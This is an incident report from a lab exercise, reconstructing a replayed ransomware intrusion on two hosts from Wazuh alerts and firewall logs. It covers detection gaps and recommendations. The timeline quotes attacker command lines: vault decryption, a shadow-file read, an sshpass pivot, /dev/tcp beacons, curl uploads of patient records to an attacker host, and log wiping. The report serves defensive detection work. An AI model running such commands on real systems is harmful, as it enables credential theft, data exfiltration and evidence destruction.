# Incident Report: Ransomware intrusion on the records segment (tuned detection)

Lab exercise. All patient data is synthetic and all hosts are lab assets.

Same intrusion as the [Run 1 report](../run1/ir-report.md), replayed after a round of detection work. Built from the Wazuh alerts and the pfSense log only, then checked against the attack record. I ran the attack, so this isn't blind. It shows how much more of the same intrusion the monitoring can now reconstruct on its own.

- **Incident ID:** LAB-2026-1206-02
- **Activity window:** 2026-12-06, 19:17 to 19:21 EST
- **Severity:** High. Credential theft, data theft over two channels, backups destroyed, records encrypted.
- **Status:** Contained (lab reset from snapshots). Two detection gaps open.

## Summary

An attacker got into the web app on Victim-01, logged into the host with a reused password, decrypted a vault of stored service credentials, looked around, and created a backdoor admin account. They used the stolen backupsvc password to move to Victim-02, took over a dormant account, read the shadow file, staged the patient records, pulled a tool down, beaconed out, sent the records out over FTP and HTTP, deleted the backups and encrypted the records. They cleared shell history and truncated the logs on both hosts on the way out.

This time almost every step raised its own alert as it happened. The first high-severity alert was the vault decrypt at 19:19:02, about 70 seconds before the encryption started.

## Affected systems and accounts

| Asset | Role in the incident |
|---|---|
| Victim-01 (10.0.0.100) | Web app host. Entry point and pivot |
| Victim-02 (10.0.0.101) | File server with the records and backups. Target |
| itadmin (Victim-01) | Admin account used for host access. Compromised |
| forticloud-sync (Victim-01) | Created by the attacker. Has sudo |
| backupsvc (Victim-02) | Service account from the vault. Used to pivot |
| svc_legacy (Victim-02) | Dormant account. Reset by the attacker |

## Timeline (EST, alert times)

| Time | Host | Event | Rule |
|---|---|---|---|
| 19:18:10 | V1 | Stolen admin token used on /api/Users from 10.100.0.2. No login behind it | 100005 |
| 19:18:46 | V1 | SSH logins as itadmin from 10.100.0.2, then sudo | 5715, 5402 |
| 19:19:02 | V1 | Vault decrypt: `cat /opt/accessctl/config.ini` and `openssl enc -d ... vault.enc` with the master key | **100011, level 12** |
| 19:19:10 | V1 | `find /home /opt /srv`, `ss -tunap`, `last` | 100012 |
| 19:19:22 | V1 | forticloud-sync created, password set, added to sudo | 5902, 5901, 5555, FIM |
| 19:19:39 | V1 | Outbound HTTP to an Ubuntu mirror (pfSense log, no alert) | none |
| 19:19:44 | V1 | sshpass installed | 2901, 2902 |
| 19:19:52 | V1 | `sshpass ... ssh backupsvc@10.0.0.101` carrying commands for V2, password on the command line | 100011, 100014, 100016 |
| 19:19:52 | V2 | SSH login as backupsvc from 10.0.0.100. svc_legacy forced change cleared, password set | 5715, **100014**, 5555, FIM on shadow |
| 19:19:53 | V1 | Connection to 10.100.0.2:8000. Tool download | **100020** |
| 19:19:53 to 19:20:02 | V1 | Five connections to 10.100.0.2:2222, each a raw `/dev/tcp` write. Beaconing | **100020**, 100016 |
| 19:19:54 | V2 | `head -5 /etc/shadow` as root | **100011, level 12** |
| 19:19:54 | V2 | `find /srv`, `ss -tunap` | 100012 |
| 19:20:04 | V2 | `tar czf /tmp/.stage/records.tgz -C /srv records` | 100015 |
| 19:20:12 | V2 | `curl -T /tmp/.stage/records.tgz ftp://10.100.0.2:2121/`, control and data connections | **100020**, 100016 |
| 19:20:16 | V2 | `curl --data-binary @/tmp/.stage/records.tgz http://10.100.0.2:8443/` | **100020**, 100016 |
| 19:20:15 to 19:20:24 | V2 | Three backup archives deleted. Every record replaced with a .ENCRT copy, ransom note R3ADM3.txt written | FIM 553, 554, 550 |
| 19:20:26 | V2 | Shell history removed, auth.log, syslog and wtmp truncated | **100013, level 12** |
| 19:20:48 | V1 | Same on V1 | **100013, level 12** |

## Entry point

Same as Run 1. The first sign is a valid admin token on /api/Users with no login behind it, which points to an authentication bypass in the web app. The SSH login as itadmin that followed used a password with no failed attempts, so the web compromise produced a credential that also worked for the OS account.

## What the evidence couldn't show

- **The bypass itself.** Still no request bodies in the web logs.
- **The authentication-details read.** The rule meant to cover it didn't fire.
- **The size of the theft.** Both uploads are confirmed by command and by connection. The command shows which file went out (`/tmp/.stage/records.tgz`, an archive of /srv/records). The byte count still isn't logged.

## Indicators (lab)

- forticloud-sync on Victim-01, created 19:19:20
- svc_legacy reset on Victim-02
- `/tmp/.stage/records.tgz` on Victim-02
- `*.ENCRT` files and `R3ADM3.txt` in /srv/records
- Connections from 10.0.0.100 and 10.0.0.101 to 10.100.0.2 on 8000, 2222, 2121 (plus a passive data port) and 8443
- SSH to itadmin from 10.100.0.2, SSH from 10.0.0.100 to backupsvc

## Impact

- Patient records encrypted
- Local backups destroyed
- Records confirmed sent out over FTP and HTTP before encryption
- Backdoor admin account on Victim-01
- Vault credentials exposed, plus the passwords that ended up on command lines

## Recommendations

Recovery is the same as Run 1: isolate both hosts, disable itadmin and backupsvc, delete forticloud-sync, reset svc_legacy, restore from off-host backups, rotate everything that was in the vault or typed on a command line.

Detection follow-up:
1. Fix the sensitive API rule (100021) and confirm it with wazuh-logtest.
2. Body logging on the login endpoint, or a WAF. The initial bypass is the last early-stage gap.
3. Replace the lab-scoped network rule with an egress allowlist for the server segment. The Ubuntu mirror connection at 19:19:39 shows what the current rule can't see.
4. False-positive pass on the new command rules before trusting their levels.
5. Collapse the duplicate rows (wrapper, sudo and pivot lines for the same action) so one action is one alert.

## Checked against the attack record

**Reconstructed correctly:** every step from the vault decrypt onward. Discovery on both hosts, the backdoor account, the lateral move and where it came from, the svc_legacy takeover, the shadow read, the tool pull, the beacons, the staging, both exfil channels and which file they carried, the backup deletion, the encryption and the log wipes on both hosts.

**Missed:** the SQL injection login and the authentication-details read. Both are known gaps with known fixes.

**Compared to Run 1:** Run 1's report had to assume the worst about what was taken. This one can say which file left, over which two channels, and at what time. The credential theft went from a level 3 sudo line nobody would read to the first level 12 alert of the incident.
